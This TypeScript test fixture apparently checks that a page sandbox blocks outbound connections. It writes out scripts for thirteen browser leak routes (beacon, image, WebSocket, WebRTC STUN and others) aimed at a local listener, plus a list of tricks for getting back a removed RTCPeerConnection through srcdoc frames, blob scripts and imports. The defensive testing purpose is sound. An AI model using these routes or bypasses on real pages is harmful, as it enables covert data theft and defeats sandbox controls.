import http from 'node:http';
import dgram from 'node:dgram';
import type { AddressInfo } from 'node:net';

/** Every way a page has to reach another server without being asked. */
export const ROUTES = [
  'fetch',
  'image',
  'style',
  'font',
  'frame',
  'worker',
  'beacon',
  'socket',
  'popup',
  'form',
  'navigation',
  'refresh',
  'peer',
] as const;

export type LeakRoute = (typeof ROUTES)[number];

export interface Listener {
  url: string;
  /** Names of the routes that got through since the last call. */
  take: () => string[];
  close: () => Promise<void>;
}

/** The script of a page that uses one route. In a real attack the address would carry the data. */
export function leakScript(route: LeakRoute, target: string): string {
  const url = `${target}/hit/${route}`;
  const script: Record<LeakRoute, string> = {
    fetch: `fetch('${url}', { mode: 'no-cors' }).catch(() => {});`,
    image: `new Image().src = '${url}';`,
    style: `document.head.append(Object.assign(document.createElement('link'), { rel: 'stylesheet', href: '${url}' }));`,
    font: `document.head.insertAdjacentHTML('beforeend', '<style>@font-face { font-family: x; src: url(${url}) } body { font-family: x }</style>');`,
    frame: `document.body.append(Object.assign(document.createElement('iframe'), { src: '${url}' }));`,
    worker: `new Worker(URL.createObjectURL(new Blob(["fetch('${url}', { mode: 'no-cors' }).catch(() => {})"])));`,
    beacon: `navigator.sendBeacon('${url}', 'leak');`,
    socket: `new WebSocket('${url.replace('http', 'ws')}');`,
    popup: `window.open('${url}');`,
    form: `document.body.insertAdjacentHTML('beforeend', '<form method="post" action="${url}"></form>'); document.forms[0].submit();`,
    navigation: `location.href = '${url}';`,
    refresh: `document.head.insertAdjacentHTML('beforeend', '<meta http-equiv="refresh" content="0;url=${url}">');`,
    peer: `const frame = document.body.appendChild(document.createElement('iframe'));
      for (const { RTCPeerConnection } of [window, frame.contentWindow]) {
        const peer = new RTCPeerConnection({ iceServers: [{ urls: '${target.replace('http://', 'stun:')}' }] });
        peer.createDataChannel('leak');
        peer.createOffer().then((offer) => peer.setLocalDescription(offer));
      }`,
  };
  return script[route];
}

const leakBody = (route: LeakRoute, script: string): string =>
  `<!doctype html><html><head><title>${route}</title></head><body><p>${route}</p>${script}</body></html>`;

export const leakPage = (route: LeakRoute, target: string): string =>
  leakBody(route, `<script>${leakScript(route, target)}</script>`);

/** The same as the files of a live page, which may only load its script. */
export const leakFiles = (route: LeakRoute, target: string): Record<string, string> => ({
  'index.html': leakBody(route, '<script src="leak.js"></script>'),
  'leak.js': leakScript(route, target),
});

/** Opens a connection from wherever it runs, if it can, and says so. */
const PEER = `const say = (word) => {
  const out = document.getElementById('out');
  if (out) out.textContent += word + ' '; else parent.postMessage(word, '*');
};
const use = (from) => {
  let Peer;
  try { Peer = from.RTCPeerConnection; } catch {}
  if (!Peer) return say('gone');
  const peer = new Peer({ iceServers: [{ urls: 'STUN' }] });
  peer.createDataChannel('leak');
  peer.createOffer().then((offer) => peer.setLocalDescription(offer));
  say('opened');
};`;

/**
 * What a page can try to get peer connections back after our line has taken them away. Without the
 * line and the policy of a live version they work, except those with `never`.
 */
export const RETURNS: { name: string; script: string; never?: true }[] = [
  { name: 'names of its own for the window', script: 'function globalThis() {} use(window);' },
  { name: 'strict mode', script: "'use strict'; use(window);" },
  {
    name: 'the prototype of the window',
    script: 'use(Object.getPrototypeOf(window));',
    never: true,
  },
  { name: 'an empty frame', script: 'use(add({}).contentWindow);', never: true },
  {
    name: 'a frame of text with a script inside',
    script: "add({ srcdoc: '<script>' + PEER + 'use(window)</' + 'script>' });",
  },
  {
    name: 'a frame of text that loads a script file',
    script: `add({ srcdoc: '<script src="' + files + 'peer.js"></' + 'script>' });`,
  },
  {
    name: 'a frame of text with a handler',
    script: `add({ srcdoc: '<img src="x:" onerror="parent.postMessage(typeof RTCPeerConnection === \\'function\\' ? \\'opened\\' : \\'gone\\', \\'*\\')">' });`,
  },
  {
    name: 'a frame that loads a page of the artifact',
    script: "add({ src: files + 'other.html' });",
    never: true,
  },
  {
    name: 'a script made from text',
    script: "load({ src: URL.createObjectURL(new Blob([PEER_AGAIN + 'use(window);'])) });",
  },
  {
    name: 'a script written into the page',
    script: "load({ textContent: PEER_AGAIN + 'use(window);' });",
  },
  { name: 'a module', script: "load({ type: 'module', src: files + 'peer.js' });" },
  { name: 'an import', script: "import(files + 'peer.js').catch(() => {});" },
];

/** The files of a page that makes one of these attempts. */
export function returnFiles(script: string, target: string): Record<string, string> {
  const peer = PEER.replace('STUN', target.replace('http://', 'stun:'));
  return {
    'index.html': `<!doctype html><body><output id="out"></output><script src="attempt.js"></script></body>`,
    'other.html': '<!doctype html><script src="peer.js"></script>',
    'peer.js': `{ ${peer} use(window); }`,
    'attempt.js': `${script.startsWith("'use strict'") ? "'use strict';" : ''}
      const files = document.currentScript.src.replace('attempt.js', '');
      const PEER = ${JSON.stringify(peer)}; const PEER_AGAIN = '{' + PEER.replaceAll('const ', 'var ') + '}';
      const make = (name, fields) => Object.assign(document.createElement(name), fields);
      const add = (fields) => document.body.appendChild(make('iframe', fields));
      const load = (fields) => document.head.append(make('script', fields));
      addEventListener('message', ({ data }) => typeof data === 'string' && say(data));
      ${peer.replaceAll('const say', 'var say').replaceAll('const use', 'var use')}
      ${script}
      say('tried');`,
  };
}

/** Another server. It also serves the pages without our policy, to show that they do work. */
export async function listen(): Promise<Listener> {
  let hits: string[] = [];
  const server = http.createServer((req, res) => {
    const [, kind, name] = (req.url ?? '').split('/');
    if (kind === 'hit') {
      hits.push(name);
      res.setHeader('Access-Control-Allow-Origin', '*');
      res.end();
      return;
    }
    const route = ROUTES.find((candidate) => candidate === name);
    res.statusCode = kind === 'control' && route ? 200 : 404;
    res.setHeader('Content-Type', 'text/html');
    res.end(res.statusCode === 200 && route ? leakPage(route, url) : '');
  });
  server.on('upgrade', (req, socket) => {
    hits.push((req.url ?? '').split('/')[2]);
    socket.destroy();
  });
  await new Promise<void>((resolve) => server.listen(0, '127.0.0.1', resolve));
  const { port } = server.address() as AddressInfo;
  const url = `http://127.0.0.1:${port}`;
  const peer = dgram.createSocket('udp4').on('message', () => hits.push('peer'));
  await new Promise<void>((resolve, reject) => {
    peer.once('error', reject).bind(port, '127.0.0.1', resolve);
  });
  return {
    url,
    take: () => {
      const taken = hits;
      hits = [];
      return taken;
    },
    close: async () => {
      peer.close();
      server.closeAllConnections();
      await new Promise((resolve) => server.close(resolve));
    },
  };
}
